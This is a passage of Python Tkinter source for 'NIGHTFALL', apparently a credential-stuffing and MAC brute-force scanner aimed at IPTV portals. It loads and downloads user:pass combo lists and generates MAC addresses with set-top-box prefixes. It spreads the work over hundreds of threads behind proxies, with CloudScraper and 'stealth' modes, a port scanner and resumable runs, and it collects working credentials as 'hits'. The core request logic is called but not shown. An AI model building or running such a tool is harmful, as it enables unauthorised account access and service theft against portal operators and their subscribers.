        fg=DIM,
        bg=PANEL,
        font=MS,
        width=9).pack(
        side='left')
    hit_limit_var = _tk.StringVar(value=str(STATE.get('hit_limit', 0)))
    nf_entry(se3, hit_limit_var, w=8).pack(side='left', padx=2)
    _tk.Label(se3, text="(0=∞)", fg=DIM, bg=PANEL, font=MS).pack(side='left')

    def _upd_hl(*a):
        try:
            with STATE_LOCK:
                STATE['hit_limit'] = max(0, int(hit_limit_var.get() or 0))
        except Exception:
            pass
    hit_limit_var.trace_add('write', _upd_hl)
    tog_row = _tk.Frame(st_body, bg=PANEL)
    tog_row.pack(fill='x', pady=2)
    cs_var = _tk.BooleanVar(value=STATE.get('cs_enabled', False))
    stl_var = _tk.BooleanVar(value=STATE.get('stealth_enabled', False))
    cmp_var = _tk.BooleanVar(value=STATE.get('compact_hits', False))
    asv_var = _tk.BooleanVar(value=STATE.get('auto_save', True))

    def _tog_cs():
        if cs_var.get():
            try:
                _init_cloudscraper()
            except Exception:
                pass
        STATE.update({'cs_enabled': cs_var.get()})

    def _tog_stl():
        STATE.update({'stealth_enabled': stl_var.get()})

    def _tog_cmp():
        STATE.update({'compact_hits': cmp_var.get()})

    def _tog_asv():
        STATE.update({'auto_save': asv_var.get()})
    tog_row.grid_columnconfigure(0, weight=1)
    tog_row.grid_columnconfigure(1, weight=1)
    for i, (var, lbl, col, cmd) in enumerate((
        (cs_var, '☁ CloudScraper', CYAN, _tog_cs),
        (stl_var, '🔒 Stealth', MAG, _tog_stl),
        (cmp_var, '📦 Compact Hits', GOLD, _tog_cmp),
            (asv_var, '💾 Auto-Save', GRN, _tog_asv))):
        _tk.Checkbutton(tog_row, text=lbl, variable=var, fg=col, bg=PANEL,
                        selectcolor=BG2, font=MS, anchor='w', command=cmd
                        ).grid(row=i//2, column=i%2, sticky='w', padx=3)

    # ═══ COMBOS (always visible) ═══
    cb_o, cb = nf_panel(
        left_inner, "📂 NIGHTFALL STRIKE · ALPHA · BRAVO · CHARLIE", CYAN)
    cb_o.pack(fill='x', pady=3)
    combo_slots = {}
    for slot, col, hot in (('alpha', CYAN, '1'),
                           ('bravo', GRN, '2'), ('charlie', MAG, '3')):
        row = _tk.Frame(cb, bg=PANEL)
        row.pack(fill='x', pady=2)
        _tk.Label(row, text=f"[{hot}]", fg=col, bg=PANEL,
                  font=MB, width=3).pack(side='left')
        _tk.Label(row, text=f"{slot.upper()} STRIKE", fg=col, bg=PANEL, font=MS, width=14,
                  anchor='w').pack(side='left')
        v = _tk.StringVar(
            value=_C.path.basename(
                STATE.get(
                    f'combo_{slot}',
                    '')) or '—')
        combo_slots[slot] = v
        _tk.Label(row, textvariable=v, fg=TEXT, bg=PANEL, font=MS, anchor='w'
                  ).pack(side='left', fill='x', expand=True)

        def _choose(s=slot, vv=v):
            p = _filedialog.askopenfilename(title=f"Load {s.upper()} combo")
            if p:
                STATE[f'combo_{s}'] = p
                vv.set(_C.path.basename(p))
                _nf_log(f"{s.upper()} combo: {_C.path.basename(p)}")

        def _online(s=slot, vv=v):
            def _w():
                p = download_online_combo(force=True, slot=s)
                if p:
                    STATE[f'combo_{s}'] = p
                    root.after(0, lambda: vv.set(_C.path.basename(p)))
                    _nf_log(f"{s.upper()} online: {_C.path.basename(p)}")
            _threading.Thread(target=_w, daemon=True).start()
        nf_pill(row, "📂", _choose, fg=col, w=2).pack(side='right', padx=1)
        nf_pill(row, "☁", _online, fg=col, w=2).pack(side='right', padx=1)

    # ═══════════════════════════════════════════════════════════════
    # CENTER: HEX RADAR + METRICS
    # ═══════════════════════════════════════════════════════════════
    center = _tk.Frame(body, bg=BG)
    center.pack(side='left', fill='both', expand=True, padx=4)
    r_o, rf = nf_panel(center, "🎯 HEX RADAR // LIVE", CYAN)
    r_o.pack(fill='both', expand=True, pady=(0, 3))
    radar_canvas = _tk.Canvas(rf, bg=BG, highlightthickness=0)
    radar_canvas.pack(fill='both', expand=True, padx=2, pady=2)

    mt_o, mt = nf_panel(center, "📊 SCAN METRICS", CYAN)
    mt_o.pack(fill='x', pady=3)
    big_row = _tk.Frame(mt, bg=PANEL)
    big_row.pack(fill='x', pady=2)
    cpm_var = _tk.StringVar(value="0")
    hits_var = _tk.StringVar(value="0")
    chk_var = _tk.StringVar(value="0/0")
    err_var = _tk.StringVar(value="0")
    eta_var = _tk.StringVar(value="—")
    for lbl, var, col in (('CPM', cpm_var, CYAN), ('HITS', hits_var, GRN),
                          ('CHK', chk_var, TEXT), ('ERR', err_var, RED),
                          ('ETA', eta_var, YEL)):
        cell = _tk.Frame(big_row, bg=PANEL)
        cell.pack(side='left', fill='x', expand=True, padx=2)
        _tk.Label(cell, text=lbl, fg=DIM, bg=PANEL, font=MS).pack()
        _tk.Label(cell, textvariable=var, fg=col, bg=PANEL,
                  font=("Consolas", 18, "bold")).pack()
    prog_var = _tk.StringVar(value="0.00%")
    _tk.Label(mt, textvariable=prog_var, fg=TEXT, bg=PANEL, font=MB
              ).pack(anchor='w', pady=(2, 1))
    prog_canvas = _tk.Canvas(mt, bg=BG2, height=10, highlightthickness=0)
    prog_canvas.pack(fill='x', pady=(0, 2))
    now_var = _tk.StringVar(value="NOW: —")
    _tk.Label(mt, textvariable=now_var, fg=CYAN, bg=PANEL, font=MS, anchor='w'
              ).pack(fill='x')
    mac_stats_var = _tk.StringVar(value="")
    _tk.Label(mt, textvariable=mac_stats_var, fg=MAG, bg=PANEL, font=MS, anchor='w'
              ).pack(fill='x')

    # ═══════════════════════════════════════════════════════════════
    # RIGHT: FEEDS
    # ═══════════════════════════════════════════════════════════════
    right_col = _tk.Frame(body, bg=BG, width=420)
    right_col.pack(side='right', fill='y')
    right_col.pack_propagate(False)

    stats_o, stats_f = nf_panel(right_col, "📊 PER-PORTAL STATS", GOLD)
    stats_o.pack(fill='x', pady=(0, 3))
    stats_text = _tk.Text(stats_f, bg=BG2, fg=GOLD, font=MS, relief='flat',
                          bd=0, height=4, wrap='none', highlightthickness=0)
    stats_text.pack(fill='x')
    _add_clipboard_support(stats_text)

    log_o, log_f = nf_panel(right_col, "📡 LIVE FEED", GRN)
    log_o.pack(fill='both', expand=True, pady=(0, 3))
    log_text = _tk.Text(log_f, bg=BG2, fg=GRN, insertbackground=GRN, font=MS,
                        relief='flat', bd=0, highlightthickness=0, wrap='word')
    lsb = _tk.Scrollbar(log_f, orient='vertical', command=log_text.yview)
    log_text.configure(yscrollcommand=lsb.set)
    lsb.pack(side='right', fill='y')
    log_text.pack(side='left', fill='both', expand=True)
    _add_clipboard_support(log_text)

    m3u_o, m3u_f = nf_panel(right_col, "📺 M3U HITS", CYAN)
    m3u_o.pack(fill='x', pady=3)
    m3u_ctrl = _tk.Frame(m3u_f, bg=PANEL)
    m3u_ctrl.pack(fill='x')
    _tk.Button(m3u_ctrl, text="📋 COPY TO CLIPBOARD", command=lambda: (root.clipboard_clear(), root.clipboard_append(m3u_feed.get('1.0', 'end').strip()), _nf_log("[+] Copied M3U feed")), bg=PANEL_HI, fg=CYAN, font=MS).pack(side='right')
    m3u_feed = _tk.Text(m3u_f, bg=BG2, fg=CYAN, font=MS, relief='flat', bd=0,
                        height=5, wrap='none', highlightthickness=0)
    m3u_feed.pack(fill='x')
    _add_clipboard_support(m3u_feed)

    mac_o, macf_f = nf_panel(right_col, "🪖 MAC HITS", MAG)
    mac_o.pack(fill='x', pady=3)
    mac_ctrl = _tk.Frame(macf_f, bg=PANEL)
    mac_ctrl.pack(fill='x')
    _tk.Button(mac_ctrl, text="📋 COPY TO CLIPBOARD", command=lambda: (root.clipboard_clear(), root.clipboard_append(mac_feed.get('1.0', 'end').strip()), _nf_log("[+] Copied MAC feed")), bg=PANEL_HI, fg=MAG, font=MS).pack(side='right')
    mac_feed = _tk.Text(macf_f, bg=BG2, fg=MAG, font=MS, relief='flat', bd=0,
                        height=5, wrap='none', highlightthickness=0)
    mac_feed.pack(fill='x')
    _add_clipboard_support(mac_feed)

    err_o, errf_f = nf_panel(right_col, "⚠ ERRORS", RED)
    err_o.pack(fill='x', pady=3)
    err_feed = _tk.Text(errf_f, bg=BG2, fg=RED, font=MS, relief='flat', bd=0,
                        height=5, wrap='word', highlightthickness=0)
    err_feed.pack(fill='x')
    _add_clipboard_support(err_feed)

    # ═══════════════════════════════════════════════════════════════
    # ═══ V4 button handlers ═══
    def _h_port():
        h = portal_a_var.get().strip() or mac_var.get().strip()
        if not h:
            _nf_log("PORT: no target")
            return
        host = h.replace(
            'http://',
            '').replace(
            'https://',
            '').split('/')[0].split(':')[0]
        _nf_log(f"Port scanning {host}...")

        def _w():
            try:
                ports = _port_scan(host, timeout=1.2, max_workers=64)
                _nf_log(f"Open ports: {ports}")
            except Exception as e:
                _nf_log(f"Port err: {e}")
        _threading.Thread(target=_w, daemon=True).start()

    def _h_combo():
        def _w():
            for slot in ('alpha', 'bravo', 'charlie'):
                p = download_online_combo(force=True, slot=slot)
                if p:
                    STATE['combo_' + slot] = p
                    _nf_log(f"{slot.upper()}: {_C.path.basename(p)}")
                else:
                    _nf_log(f"{slot.upper()} FAILED")
        _threading.Thread(target=_w, daemon=True).start()

    def _h_apply():
        try:
            with STATE_LOCK:
                STATE['threads'] = max(
                    1, min(512, int(threads_var.get() or 512)))
                STATE['delay_ms'] = max(0, int(delay_var.get() or 0))
                STATE['hit_limit'] = max(0, int(hit_limit_var.get() or 0))
                STATE['scan_mode'] = scan_mode_var.get()
            _nf_log(
                f"APPLIED — threads={ STATE['threads']} delay={ STATE['delay_ms']}ms")
        except Exception as e:
            _nf_log(f"Apply err: {e}")

    def _h_wizard():
        try:
            show_wizard(root, (BG, BG2, PANEL, BDR_HI, TEXT, CYAN, GOLD, YEL, RED, GRN, CYAN, MAG, GOLD, ORG, BG2),
                        (MS, MB, MB, MB, ML), nf_pill)
        except Exception as e:
            _nf_log(f"Wizard: {e}")

    def _h_update():
        def _w():
            has, latest, _ = check_scanner_updates()
            _nf_log(f"Update: {'v' + str(latest) if has else 'up to date'}")
        _threading.Thread(target=_w, daemon=True).start()

    def _h_sounds():
      try:
        _win = _tk.Toplevel(root)
        _win.title("🎵 Custom MP3 Sounds")
        _win.configure(bg=BG)
        _win.geometry("640x480")
        try:
            _win.transient(root)
        except Exception:
            pass
        _tk.Label(_win, text="🎵 CUSTOM MP3 SOUNDS", fg=CYAN, bg=BG,
                  font=("Consolas", 16, "bold")).pack(pady=12)
        _tk.Label(_win, text="Set custom MP3 sounds for hits and startup.",
                  fg=DIM, bg=BG, font=MS).pack()
        _tk.Label(_win, text=f"Folder: {sounds_dir()}", fg=GOLD, bg=BG,
                  font=MS).pack(pady=8)

        def _hit_status():
            for _ext in ('.mp3', '.wav', '.ogg'):
                _p = _C.path.join(sounds_dir(), 'custom_hit' + _ext)
                if _C.path.isfile(_p):
                    return f"✓ SET ({_C.path.basename(_p)})"
            return "— none"

        def _startup_status():
            for _ext in ('.mp3', '.wav', '.ogg'):
                _p = _C.path.join(sounds_dir(), 'custom_startup' + _ext)
                if _C.path.isfile(_p):
                    return f"✓ SET ({_C.path.basename(_p)})"
            return "— none"

        def _upload(kind):
            try:
                _fp = _filedialog.askopenfilename(
                    title=f"Select {kind.upper()} MP3/WAV",
                    filetypes=[("Audio", "*.mp3 *.wav *.ogg"), ("All", "*.*")])
                if not _fp:
                    return

                def _do_copy():
                    try:
                        _ext = _C.path.splitext(_fp)[1].lower() or ".mp3"
                        _dest = _C.path.join(sounds_dir(), f"custom_{kind}{_ext}")
                        _shutil.copy2(_fp, _dest)
                        _canon = _C.path.join(sounds_dir(), f"custom_{kind}.mp3")
                        if _dest != _canon:
                            try:
                                _shutil.copy2(_fp, _canon)
                            except Exception:
                                pass
                        _nf_log(f"[+] Custom {kind} MP3 set: {_C.path.basename(_fp)}")
                    except Exception as _e:
                        _nf_log(f"[!] Upload copy error: {_e}")
                    try:
                        root.after(0, _finish)
                    except Exception:
                        pass

                def _finish():
                    try:
                        _win.destroy()
                    except Exception:
                        pass
                    try:
                        _h_sounds()
                    except Exception:
                        pass

                _threading.Thread(target=_do_copy, daemon=True).start()
            except Exception as _e:
                _nf_log(f"[!] Upload error: {_e}")

        def _clear(kind):
            try:
                for _ext in ('.mp3', '.wav', '.ogg'):
                    _p = _C.path.join(sounds_dir(), f"custom_{kind}{_ext}")
                    if _C.path.isfile(_p):
                        _C.remove(_p)
                _nf_log(f"[+] Custom {kind} sound removed")
                _win.destroy()
                _h_sounds()
            except Exception as _e:
                _nf_log(f"[!] Clear error: {_e}")

        def _open_sounds_folder():
            try:
                _open_folder(sounds_dir())
            except Exception:
                pass

        _hit_st = _hit_status()
        _st_st = _startup_status()

        _tk.Label(_win, text=f"HIT SOUND: {_hit_st}",
                  fg=(GRN if "SET" in _hit_st else DIM), bg=BG, font=MB).pack(pady=(14, 2))
        hf = _tk.Frame(_win, bg=BG)
        hf.pack(fill="x", padx=60, pady=2)
        _tk.Button(hf, text="📂 UPLOAD HIT MP3", command=lambda: _upload("hit"),
                   bg=PANEL_HI, fg=GRN, font=MB).pack(side="left", fill="x", expand=True, padx=2)
        _tk.Button(hf, text="▶ PREVIEW", command=play_hit_sound,
                   bg=PANEL_HI, fg=CYAN, font=MB).pack(side="left", padx=2)
        _tk.Button(_win, text="✖ REMOVE HIT MP3", command=lambda: _clear("hit"),
                   bg=PANEL_HI, fg=RED, font=MS).pack(fill="x", padx=60, pady=2)

        _tk.Label(_win, text=f"STARTUP SOUND: {_st_st}",
                  fg=(GRN if "SET" in _st_st else DIM), bg=BG, font=MB).pack(pady=(16, 2))
        sf = _tk.Frame(_win, bg=BG)
        sf.pack(fill="x", padx=60, pady=2)
        _tk.Button(sf, text="📂 UPLOAD STARTUP MP3", command=lambda: _upload("startup"),
                   bg=PANEL_HI, fg=GRN, font=MB).pack(side="left", fill="x", expand=True, padx=2)
        _tk.Button(sf, text="▶ PREVIEW", command=play_startup_sound,
                   bg=PANEL_HI, fg=CYAN, font=MB).pack(side="left", padx=2)
        _tk.Button(_win, text="✖ REMOVE STARTUP MP3", command=lambda: _clear("startup"),
                   bg=PANEL_HI, fg=RED, font=MS).pack(fill="x", padx=60, pady=2)

        _tk.Button(_win, text="📁 OPEN SOUNDS FOLDER", command=_open_sounds_folder,
                   bg=PANEL_HI, fg=CYAN, font=MB).pack(fill="x", padx=60, pady=(20, 4))
        _tk.Button(_win, text="✖ CLOSE", command=_win.destroy,
                   bg=PANEL_HI, fg=DIM, font=MB).pack(fill="x", padx=60, pady=4)
      except Exception as _e:
        try:
            _nf_log(f"Sounds dialog err: {_e}")
        except Exception:
            pass

    def _h_mute():
        global SOUND_PLAY_ENABLED
        SOUND_PLAY_ENABLED = not SOUND_PLAY_ENABLED
        _nf_log(f"Sound {'ON' if SOUND_PLAY_ENABLED else 'OFF'}")

    def _h_clear():
        try:
            log_text.delete('1.0', 'end')
            err_feed.delete('1.0', 'end')
            m3u_feed.delete('1.0', 'end')
            mac_feed.delete('1.0', 'end')
        except Exception:
            pass

    # BOTTOM ACTION BAR
    # ═══════════════════════════════════════════════════════════════
    bottom = _tk.Frame(root, bg=BG, height=60)
    bottom.pack(fill='x', side='bottom')
    bottom.pack_propagate(False)
    _tk.Frame(bottom, bg=BDR_HI, height=1).pack(fill='x', side='top')
    ib = _tk.Frame(bottom, bg=BG)
    ib.pack(fill='both', expand=True, padx=6, pady=8)

    # ═══════════════════════════════════════════════════════════════
    # HANDLERS
    # ═══════════════════════════════════════════════════════════════
    def _apply_all():
        with STATE_LOCK:
            STATE['portal'] = portal_a_var.get().strip()
            STATE['portal_secondary'] = portal_b_var.get().strip()
            STATE['mac_portal'] = mac_var.get().strip()

    def gui_fire():
        global HIT_LIMIT_REACHED
        with STATE_LOCK:
            if STATE.get('running', False):
                _nf_log("⚠ Already running — press ⏹ ABORT or ⏸ STANDBY first")
                return
        HIT_LIMIT_REACHED = False
        _apply_all()
        with STATE_LOCK:
            mode = STATE.get('scan_mode', 'm3u')
        # Snapshot for safety
        with STATE_LOCK:
            mp = STATE.get(
                'mac_portal',
                '').replace(
                'http://',
                '').replace(
                'https://',
                '').split('/')[0]
            portal = STATE.get(
                'portal',
                '').replace(
                'http://',
                '').replace(
                'https://',
                '').split('/')[0]
        _nf_log(f"🔥 FIRE — mode={mode.upper()}")
        STOP_FLAG.clear()
        PAUSE_FLAG.clear()
        if mode in ('mac', 'both'):
            if mp:
                with STATE_LOCK:
                    STATE['mac_portal'] = mp
                    STATE['running'] = True
                    STATE['status'] = 'MAC-ENGAGED'
                    STATE['start_time'] = _time.time()
                    safe_mp = re.sub(r'[^A-Za-z0-9_.-]', '_', mp.split(':')[0])
                    STATE['mac_hit_file'] = _C.path.join(mac_hits_dir(),
                                                         f'ALPHA_MAC_HITS_{safe_mp}.txt')
                try:
                    RADAR_BEEP.start()
                except Exception:
                    pass
                try:
                    play_hit_sound()
                except Exception:
                    pass
                if STATE.get('mac_autogen', True):
                    _start_mac_generator()
                    burst = _mac_force_seed(5000)
                    with STATE_LOCK:
                        STATE['total'] += burst
                    _nf_log(
                        f"MAC auto-gen ON ({STATE.get('mac_gen_mode', 'random')}) — seeded {burst} MACs")
                with MAC_OUI_LOCK:
                    sel_count = len(MAC_OUI_SELECTED)
                if sel_count == 0:
                    _nf_log(
                        "WARN: no MAC OUIs selected — defaulting to 00:1A:79/00:1B:79")
                    with MAC_OUI_LOCK:
                        MAC_OUI_SELECTED.update({'00:1A:79', '00:1B:79'})
                n_mac = int(STATE.get('mac_scan_workers', 256))
                # PRE-FLIGHT: for large sweeps, test proxies first (async)
                if n_mac >= 50 and len(_PROXY_LIST) > 0:
                    def _pf_thread(_p=mp, _n=n_mac):
                        try:
                            _pf = _mac_preflight_test(_p, n=5)
                            if _pf['tested'] > 0:
                                if _pf['ok'] == 0:
                                    _nf_log(f"⚠ MAC pre-flight: 0/{_pf['tested']} proxies OK — consider fetching fresh proxies")
                                elif _pf['ok'] < _pf['tested']:
                                    _nf_log(f"MAC pre-flight: {_pf['ok']}/{_pf['tested']} proxies OK (best {_pf['best_ms']}ms)")
                                else:
                                    _nf_log(f"MAC pre-flight: all {_pf['tested']} proxies OK (best {_pf['best_ms']}ms)")
                        except Exception:
                            pass
                    _threading.Thread(target=_pf_thread, daemon=True, name="mac-preflight").start()
                _mac_spawn_workers(n_mac)
                _nf_log(f"MAC workers: {n_mac}")
                # V4: seed MAC combo files
                try:
                    _mc_ps = [
                        STATE.get(
                            'mac_combo_' +
                            s,
                            '') for s in (
                            'spartan',
                            'titan',
                            'vanguard')]
                    _mc_ps = [p for p in _mc_ps if p and _C.path.isfile(p)]
                    if _mc_ps:
                        _seeded = _mac_seed_from_files(_mc_ps)
                        with STATE_LOCK:
                            STATE['total'] += _seeded
                        _nf_log(
                            f"MAC combos seeded: {_seeded} from { len(_mc_ps)} file(s)")
                except Exception:
                    pass
            else:
                _nf_log("MAC mode selected but MAC portal is empty")
        if mode in ('m3u', 'both'):
            with STATE_LOCK:
                _pb_local = STATE.get(
                    'portal_secondary',
                    '').replace(
                    'http://',
                    '').replace(
                    'https://',
                    '').split('/')[0]
            if not portal and not _pb_local:
                _nf_log("M3U mode selected but TARGET A and TARGET B are both empty")
            else:
                with STATE_LOCK:
                    paths = [p for p in (STATE.get('combo_alpha'),
                                         STATE.get('combo_bravo'),
                                         STATE.get('combo_charlie')) if p]
                if not paths:
                    _nf_log("No M3U combos loaded — use 📂 or ☁ buttons")
                else:
                    _targets = []
                    if portal:
                        _targets.append(('A', portal))
                    if _pb_local and _pb_local != portal:
                        _targets.append(('B', _pb_local))

                    def _run_m3u_target(_lbl, _tgt, _skip, _total_lines):
                        _safe = re.sub(
                            r'[^A-Za-z0-9_.-]', '_', _tgt.split(':')[0])
                        with STATE_LOCK:
                            STATE['portal'] = _tgt
                            STATE['hit_file'] = _C.path.join(hits_dir(),
                                                             f'ALPHA_HITS_{_safe}.txt')
                            STATE['running'] = True
                            STATE['status'] = f'ENGAGED-{_lbl}'
                            if not STATE.get('start_time'):
                                STATE['start_time'] = _time.time()
                            STATE['total'] = max(
                                STATE.get('total', 0), _total_lines)
                            STATE['checked'] = _skip
                        _STREAM_DONE.clear()
                        try:
                            while True:
                                _STREAM_QUEUE.get_nowait()
                        except _queue.Empty:
                            pass
                        except Exception:
                            pass
                        _thr = int(STATE.get('threads', 64))
                        _nf_log(f"[TARGET {_lbl}] {_tgt}: {_total_lines} combos, "
                                f"{_thr} workers, resume={_skip}")
                        _threading.Thread(target=_stream_dispatcher,
                                          args=(paths, 500, _skip),
                                          daemon=True,
                                          name=f"disp-{_lbl}").start()
                        _ws = []
                        for _i in range(_thr):
                            _w = _threading.Thread(target=_stream_worker,
                                                   args=(_i,), daemon=True,
                                                   name=f"m3u-{_lbl}-{_i}")
                            _w.start()
                            _ws.append(_w)
                        for _w in _ws:
                            try:
                                _w.join(timeout=86400)
                            except Exception:
                                pass
                        try:
                            _save_combo_progress(_tgt, STATE.get('checked', 0),
                                                 STATE.get('total', 0))
                        except Exception:
                            pass

                    def _load():
                        try:
                            total_lines = _count_combo_lines(paths)
                            _nf_log(
                                f"Combos: {total_lines} × { len(_targets)} target(s)")
                            for _lbl, _tgt in _targets:
                                if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                                    break
                                _skip = 0
                                _prog = _load_combo_progress(_tgt)
                                if _prog and _prog.get('checked', 0) > 0:
                                    _skip = int(_prog.get('checked', 0))
                                    _nf_log(
                                        f"[TARGET {_lbl}] RESUME: skip {_skip}")
                                _run_m3u_target(_lbl, _tgt, _skip, total_lines)
                                if len(_targets) > 1 and not STOP_FLAG.is_set():
                                    _nf_log(
                                        f"TARGET {_lbl} complete — moving to next target")
                            if not STOP_FLAG.is_set():
                                with STATE_LOCK:
                                    STATE['running'] = False
                                    STATE['status'] = f"COMPLETE — { STATE.get( 'hits', 0)} hits"
                                _nf_log(f"ALL M3U TARGETS COMPLETE — "
                                        f"{STATE.get('hits', 0)} total hits")
                        except Exception as e:
                            _nf_log(f"M3U stream err: {e}")
                    _threading.Thread(target=_load, daemon=True).start()

    def gui_standby():
        _apply_all()
        try:
            RADAR_BEEP.stop()
        except Exception:
            pass
        play_standby_sound()
        with STATE_LOCK:
            STATE['running'] = False
            STATE['status'] = 'STAND-BY'
        PAUSE_FLAG.set()
        STOP_FLAG.set()
        _nf_log("⏸ STAND-BY")

    def gui_abort():
        try:
            RADAR_BEEP.stop()
        except Exception:
            pass
        play_abort_sound()
        STOP_FLAG.set()
        PAUSE_FLAG.set()
        _ABORT_REQUESTED.set()
        _stop_mac_generator()
        with STATE_LOCK:
            STATE['running'] = False
            STATE['status'] = 'ABORTED'
        _nf_log("⏹ ABORTED")

    def gui_resume():
        _apply_all()
        PAUSE_FLAG.clear()
        STOP_FLAG.clear()
        _ABORT_REQUESTED.clear()
        with STATE_LOCK:
            STATE['running'] = True
            STATE['status'] = 'ENGAGED'
            _mode = STATE.get('scan_mode', 'm3u')
        
        # Respawn MAC workers if they died on standby
        if _mode in ('mac', 'both'):
            alive = sum(1 for t in MAC_WORKER_THREADS if t.is_alive())
            if alive == 0:
                _nf_log("Respawning MAC workers...")
                n_mac = int(STATE.get('mac_scan_workers', 256))
                _mac_spawn_workers(n_mac)
                
        try:
            RADAR_BEEP.start()
        except Exception:
            pass
        _nf_log("▶ RESUMED")

    def _export_log():
        try:
            p = _filedialog.asksaveasfilename(defaultextension='.txt',
                                              initialfile='nightfall_log.txt')
            if p:
                with open(p, 'w', encoding='utf-8') as f:
                    f.write(log_text.get('1.0', 'end'))
                _nf_log(f"Exported: {p}")
        except Exception:
            pass

    # Scan mode radio
    scan_mode_var = _tk.StringVar(value=STATE.get('scan_mode', 'm3u'))

    def _set_mode(m):
        with STATE_LOCK:
            STATE['scan_mode'] = m
        scan_mode_var.set(m)
    mode_row = _tk.Frame(mt, bg=PANEL)
    mode_row.pack(fill='x', pady=(4, 2))
    _tk.Label(
        mode_row,
        text="MODE:",
        fg=DIM,
        bg=PANEL,
        font=MB).pack(
        side='left')
    for v, lbl, col in (('m3u', 'M3U', GRN),
                        ('mac', 'MAC', MAG), ('both', 'BOTH', CYAN)):
        _tk.Radiobutton(mode_row, text=lbl, variable=scan_mode_var, value=v,
                        fg=col, bg=PANEL, selectcolor=BG2, font=MB,
                        indicatoron=False, width=7, relief='flat', bd=1,
                        command=lambda val=v: _set_mode(val)).pack(side='left', padx=2)

    # ═══════════════════════════════════════════════════════════════
    def _h_combo_cleaner():
        win = _tk.Toplevel(root)
        win.title("Combo Cleaner")
        win.geometry("820x620"); win.configure(bg=BG)
        win.transient(root); win.lift(); win.focus_force()
        _tk.Label(win, text="🧹 COMBO CLEANER / DEDUPLICATOR", font=("Consolas", 16, "bold"), fg=CYAN, bg=BG).pack(pady=8)
        _tk.Label(win, text="Removes duplicates and malformed lines.", fg=TEXT, bg=BG, font=("Segoe UI", 10)).pack(pady=2)
        prog = _ttk.Progressbar(win, orient="horizontal", mode="determinate"); prog.pack(fill="x", padx=20, pady=8)
        stats_lbl = _tk.Label(win, text="Ready.", fg=GOLD, bg=BG, font=("Courier New", 10, "bold"))
        stats_lbl.pack(anchor="w", padx=15)
        log_box = _tk.Text(win, height=14, bg=BG2, fg=GRN, font=("Consolas", 11))
        log_box.pack(fill="both", expand=True, padx=10, pady=5)
        _add_clipboard_support(log_box)
        btn_frame = _tk.Frame(win, bg=BG); btn_frame.pack(pady=8)
        open_btn = _tk.Button(btn_frame, text="📁 OPEN CLEANED FILE", state="disabled", bg=PANEL_HI, fg=TEXT, font=("Segoe UI", 10, "bold"))
        _out = [None]
        def _clean():
            fp = _filedialog.askopenfilename(filetypes=[("Text", "*.txt"), ("All", "*.*")])
            if not fp: return
            log_box.delete("1.0", "end"); prog['value'] = 5; win.update_idletasks()
            def _do():
                try:
                    with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
                        lines = f.readlines()
                    seen = set(); clean = []; removed = []
                    for i, raw in enumerate(lines, 1):
                        st = raw.strip()
                        if not st: removed.append((i, raw.rstrip(), 'EMPTY')); continue
                        if ':' not in st: removed.append((i, raw.rstrip(), 'NO COLON')); continue
                        if st in seen: removed.append((i, raw.rstrip(), 'DUPLICATE')); continue
                        seen.add(st); clean.append(st)
                    prog['value'] = 80
                    _out[0] = fp.rsplit('.', 1)[0] + '_CLEAN.txt'
                    with open(_out[0], 'w', encoding='utf-8') as f:
                        f.write('\n'.join(clean))
                    prog['value'] = 100
                    def _ui():
                        log_box.insert(_tk.END, "="*58 + "\n")
                        log_box.insert(_tk.END, f"[+] ORIGINAL : {len(lines)}\n[+] KEPT     : {len(clean)}\n[+] REMOVED  : {len(removed)}\n")
                        log_box.insert(_tk.END, "="*58 + "\n")
                        log_box.insert(_tk.END, f"[+] SAVED -> {_out[0]}\n\n")
                        if removed:
                            log_box.insert(_tk.END, f"[-] REMOVED LINES (first 200 of {len(removed)}):\n")
                            for ln, raw, why in removed[:200]:
                                log_box.insert(_tk.END, f"    L{ln:<5} [{why:<9}] {raw[:70]}\n")
                        log_box.see(_tk.END)
                        stats_lbl.config(text=f"Done: {len(lines)} -> {len(clean)}")
                        open_btn.config(state="normal", command=lambda: _open_folder(_C.path.dirname(_out[0])))
                    root.after(0, _ui)
                except Exception as e:
                    root.after(0, lambda error=e: log_box.insert(_tk.END, f"\n[!] {error}\n"))
            _threading.Thread(target=_do, daemon=True).start()
        _tk.Button(btn_frame, text="📂 SELECT & CLEAN", command=_clean, bg=GRN, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left", padx=8)
        open_btn.pack(side="left", padx=8)
        _tk.Button(btn_frame, text="🗑 CLEAR", command=lambda: log_box.delete("1.0", _tk.END), bg=RED, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left", padx=8)

    def _h_debugger():
        win = _tk.Toplevel(root)
        win.title("Live Request/Response Debugger")
        win.geometry("850x550")
        win.configure(bg=BG)
        win.transient(root); win.lift(); win.focus_force()
        _tk.Label(win, text="🐞 LIVE DEBUGGER", font=("Consolas", 16, "bold"), fg=MAG, bg=BG).pack(pady=8)
        txt = _tk.Text(win, bg=BG2, fg=MAG, font=("Consolas", 11))
        txt.pack(fill="both", expand=True, padx=10, pady=5)
        _add_clipboard_support(txt)
        def _refresh():
            if not win.winfo_exists(): return
            txt.delete("1.0", _tk.END)
            lines = list(_DEBUG_FEED)
            if not lines: txt.insert(_tk.END, "Waiting for requests... (Enable 'Live Debugger' in settings)")
            else:
                txt.insert(_tk.END, "\n".join(lines))
                txt.see(_tk.END)
            win.after(1000, _refresh)
        def _clear():
            _DEBUG_FEED.clear(); txt.delete("1.0", _tk.END)
        _tk.Button(win, text="🗑 CLEAR", command=_clear, bg=RED, fg="white", font=("Segoe UI", 10, "bold")).pack(pady=5)
        _refresh()

    def _h_converter():
        win = _tk.Toplevel(root)
        win.title("Universal Converter")
        win.geometry("950x700"); win.configure(bg=BG)
        win.transient(root); win.lift(); win.focus_force()
        _tk.Label(win, text="⚙ UNIVERSAL CONFIG CONVERTER + FIXER", font=("Consolas", 16, "bold"), fg=CYAN, bg=BG).pack(pady=8)
        _tk.Label(win, text="Supports: .loli .svb .anom .ob2 .obm .json .txt", fg=DIM, bg=BG).pack()
        txt_in = _tk.Text(win, height=10, bg=BG2, fg=GRN, font=("Consolas", 10))
        txt_in.pack(fill="both", expand=True, padx=10, pady=5)
        _add_clipboard_support(txt_in)
        prog = _ttk.Progressbar(win, orient="horizontal", mode="determinate"); prog.pack(fill="x", padx=20, pady=4)
        issues_lbl = _tk.Label(win, text="", fg=GOLD, bg=BG, font=("Courier New", 9, "bold"))
        issues_lbl.pack()
        txt_out = _tk.Text(win, height=10, bg=BG2, fg=GOLD, font=("Consolas", 10))
